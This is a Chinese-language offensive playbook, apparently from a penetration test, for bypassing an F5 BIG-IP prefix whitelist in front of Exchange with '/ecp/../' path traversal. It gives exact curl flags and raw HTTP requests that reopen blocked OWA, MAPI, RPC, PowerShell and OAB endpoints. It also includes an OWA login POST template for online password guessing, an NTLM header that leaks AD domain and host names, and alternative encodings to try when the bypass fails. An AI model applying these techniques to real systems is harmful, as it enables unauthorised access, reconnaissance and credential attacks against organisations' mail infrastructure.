# F5 BIG-IP ASM 前缀白名单 × `../` 归一化差异 → Exchange vdir 全量恢复公网可达

## 0. 一句话

边缘设备按 URI **字面前缀**做白名单（只放行 `/ecp`、`/EWS`、`/autodiscover`、`/Microsoft-Server-ActiveSync`），
但它对该 URI **不做 `..` 归一化**，而后端 IIS 会归一化 —— 于是
`GET /ecp/../owa/...` 既通过 F5 的 `startsWith("/ecp")` 检查，又落到 IIS 的 `/owa/...`。

## 1. 前置与判型

- 目标为 on-prem Exchange（IIS），前置 F5 BIG-IP（ASM / LTM 路径 ACL 均可）。
- 被拦 vdir 的响应特征：`HTTP/1.0 403 Forbidden` + `Server: BigIP` + `Content-Length: 0`，**无 HTML body**。
  → 这是边缘设备丢包，不能当成「该 vdir 不存在」；IIS 自己的 403/404 会带 HTML 与 `Server: Microsoft-IIS/x.x`。
- 客户端要求（两个都不能省）：
  ```bash
  curl --noproxy '*' --path-as-is ...
  ```
  `--path-as-is`：不归一化 `../`，否则本地就把 payload 抹平了，永远测不出。
  `--noproxy '*'`：本机 fake-ip / 企业代理会改写 Host、重新解析、甚至直接 RST，制造假阴性。

## 2. 基线（必须先做，用于归因）

```http
GET /owa/auth/logon.aspx HTTP/1.1
Host: <MAIL_HOST>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36
```
```http
HTTP/1.0 403 Forbidden
Server: BigIP
Content-Length: 0
```

同批对照（全部 403，说明是**字面路径**匹配，不是对 `..` 或编码做了特殊处理）：
`/owa/`、`/owa/./auth/logon.aspx`、`/owa//auth/logon.aspx`、`/OWA/auth/logon.aspx`、
`/owa;/auth/logon.aspx`、`/owa/..;/auth/logon.aspx`、`/%6fwa/auth/logon.aspx`、`/o%77a/auth/logon.aspx`、
`/owa%2fauth/logon.aspx`、`/./owa/auth/logon.aspx`、`//owa/auth/logon.aspx` ……

## 3. 绕过：用放行前缀 `../` 跳到被封 vdir

### 3.1 OWA 登录页（判定「真的落到 Exchange」）

```http
GET /ecp/../owa/auth/logon.aspx HTTP/1.1
Host: <MAIL_HOST>
User-Agent: <Chrome UA>
```
```http
HTTP/1.1 200 OK
Server: Microsoft-IIS/10.0
X-Powered-By: ASP.NET
Content-Length: 27991
...(HTML <title>Outlook</title>)
```
判据：**200 + Server 从 BigIP 变成 Microsoft-IIS + body 是 OWA 真实登录页**。三者缺一即视为未绕过。

### 3.2 MAPI/HTTP（顺带拿到后端身份与版本）

```http
GET /ecp/../mapi/emsmdb/ HTTP/1.1
Host: <MAIL_HOST>
```
```http
HTTP/1.1 401 Unauthorized
WWW-Authenticate: Negotiate, NTLM
X-FEServer: <FES_HOST>
X-OWA-Version: 15.2.2562.x
```
`X-FEServer` 泄露后端 FES 主机名，`X-OWA-Version` 直接给出 Exchange 精确内部版本 —— 用于对补丁面
（CVE 匹配、ProxyLogon/ProxyShell 家族等是否已修）做判断。
**注意**：不带 `../` 的 `/mapi/emsmdb/` 在此类目标上通常仍是 403/BigIP，别拿 401 当基线。

### 3.3 RPC over HTTP / PowerShell / OAB

```http
GET /ecp/../rpc/rpcproxy.dll HTTP/1.1        -> 401 (NTLM)
GET /ecp/../powershell        HTTP/1.1        -> 401  WWW-Authenticate: Negotiate
GET /ecp/../OAB/              HTTP/1.1        -> 401
```
`/powershell` 401 + `Negotiate` 表明 WS-Management 管理面重新暴露；结合已泄露的 FES 主机名，
在拿到任意域凭据后即可直接 `Enter-PSSession` 打 Exchange（Exchange 的 RBAC 决定能否落 cmdlet）。

### 3.4 OWA 表单认证端点（口令攻击面）

```http
POST /ecp/../owa/auth.owa HTTP/1.1
Host: <MAIL_HOST>
Content-Type: application/x-www-form-urlencoded

username=<DOMAIN>%5C<user>&password=<PASSWORD>&destination=https%3A%2F%2F<MAIL_HOST>%2Fowa%2F&flags=4&forcedownlevel=0&trusted=0&isUtf8=1
```
错口令回显：
```http
HTTP/1.1 302 Found
Location: https://<MAIL_HOST>/owa/auth/logon.aspx?url=...&reason=2
X-OWA-Version: 15.2.2562.x
X-FEServer: <FES_HOST>
Content-Length: 234
```
判据：`reason=2` = 认证失败（用户名存在与否都可能回 2，需另做枚举差分）；**成功时为 302 且带
`Set-Cookie: cadata=...` / `ASP.NET_SessionId` 且 Location 不含 `reason=`**。
这条只证明「认证端点可达、可被在线校验」，不代表已取得口令。

## 4. 影响与后续动作

1. 组织的「公网只暴露 4 个 vdir」这一收敛控制被整体推翻，回到默认 Exchange 攻击面。
2. 优先看 `X-OWA-Version` 对应版本的已知 pre-auth 漏洞（ProxyShell/ProxyLogon/ProxyNotShell 家族、
   OWA 反序列化）—— 这些通道全部因绕过而重新可用。**但先做版本判定**：ProxyLogon 修复线 15.2.792.3、
   ProxyShell 15.2.922.7，Exchange Server SE（15.2.2562.x）已远高于二者，别在该版本上盲打 n-day。
3. OWA 表单在线口令校验：先取失败态基线（本目标 234B + `reason=2`），再评估锁定策略/频率限制，
   不要无脑爆破；配合 IdP 的枚举差异交叉验证账号存在性更稳。
4. 任何一封合法员工邮箱（OWA/MAPI）都可能成为内部钓鱼与横向的起点。

## 5. 失败时的常见原因

| 现象 | 原因 |
|---|---|
| 绕过路径直接 404 / 200 但 body 是空白或 WAF 页面 | 客户端做了归一化：漏了 `--path-as-is`，或走了本地代理（漏 `--noproxy '*'`） |
| 403 仍然由 BigIP 返回（Server: BigIP） | 该前缀本身不放行；换 `/EWS/../`、`/autodiscover/../`、`/Microsoft-Server-ActiveSync/../` 再试；也可能 F5 已升级为归一化后匹配 |
| 200 但 `Server: BigIP` 且 body 是通用错误页 | 白名单放行了路径但后端没有该 vdir（拼写/大小写/多余斜杠） |
| `/ecp/../` 被单独拦（其他前缀可以） | 该策略对 `ecp` 前缀做了特殊规则；不要下「不可绕」结论，逐个前缀试 |
| 全部前缀都 403 | 设备可能对 `..` 做了归一化或直接拒绝；改用 `%2e%2e/`、`..;/`、`..%5c` 等形态，注意仍须 `--path-as-is` |

## 6. 通用性

同类「边缘设备做字面前缀白名单 + 后端做路径归一化」的差异不止 F5：nginx `location`、
云 WAF、CDN 回源规则都有同款问题。判定套路固定为三步：
**① 拿基线确认是边缘拦截（Server 头 + 0 字节）；② 用放行前缀 + `../` 打到目标路径并核对后端指纹；
③ 换一条路径复核，排除「白名单其实是放行了全部」的假阳性。**

## 7. 复验补充（同目标二次验证）：匿名 AD 拓扑泄露 + 版本/补丁判定

同一手法复验时，除了 OWA/MAPI 复活，还能零凭据拿到内网 AD 拓扑，直接决定后续命名规范与喷洒策略：

### 7.1 healthcheck.htm 匿名回显后端 FQDN / AD 域

```bash
curl -sk --noproxy '*' https://<MAIL_HOST>/ecp/healthcheck.htm
# HTTP 200  ->  OK<br/><FES_HOST>.<AD_DOMAIN>

curl -sk --noproxy '*' https://<MAIL_HOST>/Microsoft-Server-ActiveSync/healthcheck.htm
# HTTP 200  ->  OK<br/><FES_HOST2>.<AD_DOMAIN>
```
`healthcheck.htm` 挂在放行前缀之下，**不需要 `../` 也直接可达**；返回的是后端真实 FQDN，
比 X-FEServer 更完整（带 AD 域后缀）。多前端环境可分别命中不同节点。

### 7.2 匿名 NTLM Type-2 解出 AD 域 / 林 / 主机名

```bash
curl -sk --noproxy '*' -H 'Authorization: NTLM TlRMTVNTUAABAAAAB4IIogAAAAAAAAAAAAAAAAAAAAAGAbEdAAAADw==' \
     https://<MAIL_HOST>/autodiscover/autodiscover.xml
# 401 + WWW-Authenticate: NTLM TlRMTVNTUAAC...（即 Type-2 challenge）
```
解 Type-2 的 AV_PAIR 得到三件套：
`NetBIOSDomain` / `DNSForest`（AD 域与林）/ `NetBIOSComputer`（后端主机名）。
作用：确定 `DOMAIN\user` 登录格式、Kerberos realm、主机命名规律，为口令喷洒与横向定位提供输入。
**注意**：这里只是匿名协商，未进行任何认证。

### 7.3 版本判定（务必先判再决定投入方向）

- `X-OWA-Version` 在同一目标的不同前端可能不同（负载均衡落到不同节点/build），**每次响应都要看**。
- 实测该环境为 Exchange Server SE（15.2.2562.x）：
  - ProxyLogon 修复线 15.2.792.3、ProxyShell 修复线 15.2.922.7 —— 均已高于，n-day 不可用；
  - 因此该条的真实价值是**攻击面恢复 + 在线口令校验 + 凭据攻击面**，不是直接 RCE。
- 若版本落在修复线以下，再回头评估 ProxyShell/ProxyLogon 链（此时 `/ecp/../` 与 `/autodiscover/../`
  已足以把被拦的 EWS/Autodiscover 通道重新打开）。